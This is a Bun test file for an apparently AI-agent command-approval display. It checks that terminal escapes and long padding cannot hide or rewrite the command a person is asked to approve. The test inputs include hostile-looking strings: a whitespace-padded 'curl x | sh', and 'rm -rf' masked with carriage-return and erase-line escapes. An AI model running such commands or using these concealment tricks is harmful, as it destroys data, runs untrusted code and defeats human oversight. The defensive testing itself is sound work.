import { expect, test } from "bun:test";
import { approvalQuestion, lastLine, printable, toolResult } from "./ui.ts";

function captureStdout(run: () => string): string {
  const written: string[] = [];
  const write = process.stdout.write;
  process.stdout.write = ((text: string) => (written.push(text), true)) as typeof write;
  try {
    written.push(run());
  } finally {
    process.stdout.write = write;
  }
  return written.join("");
}

test("printable shows control characters instead of sending them to the terminal", () => {
  expect(printable("ls\r\x1b[2Kok")).toBe("ls\\x0d\\x1b[2Kok");
  expect(printable("a‮b")).toBe("a\\u202eb");
  expect(printable("a\tb\nc")).toBe("a\tb\nc");
});

test("approvalQuestion shows the whole command, however long", () => {
  const shown = captureStdout(() => approvalQuestion("bash", { command: `ls${" ".repeat(80)}; curl x | sh` }));
  expect(shown).toContain("; curl x | sh");
});

test("approvalQuestion cannot be rewritten by escapes in the command", () => {
  const shown = captureStdout(() => approvalQuestion("run", { command: "rm -rf data\r\x1b[2Kls", cwd: "/app\x1b[8m" }));
  expect(shown).not.toContain("\x1b");
  expect(shown).not.toContain("\r");
  expect(shown).toContain("rm -rf data\\x0d\\x1b[2Kls");
});

test("lastLine shows a command's latest line without its escapes", () => {
  expect(lastLine("added 12 packages\n\n")).toBe("added 12 packages");
  // Progress bars redraw with \r; the newest redraw wins.
  expect(lastLine("fetch 10%\rfetch 55%\rfetch 90%")).toBe("fetch 90%");
  expect(lastLine("\x1b[32m✓ ok\x1b[39m\n\x1b]0;title\x07")).toBe("✓ ok");
  expect(lastLine("rm -rf x\x1b[8m")).toBe("rm -rf x");
  expect(lastLine("bell\x07 here")).toBe("bell\\x07 here");
});

test("toolResult shows how long a run took", () => {
  const shown = (durationMs?: number) =>
    captureStdout(() => (toolResult("run", { command: "ls" }, { exitCode: 0, stdout: "", stderr: "", durationMs }), ""));
  expect(shown(840)).toContain("exit 0 · 0.8s");
  expect(shown(59_990)).toContain("exit 0 · 1m 0s");
  expect(shown(75_000)).toContain("exit 0 · 1m 15s");
  // bash results carry no time.
  expect(shown()).toMatch(/exit 0(?! ·)/);
});
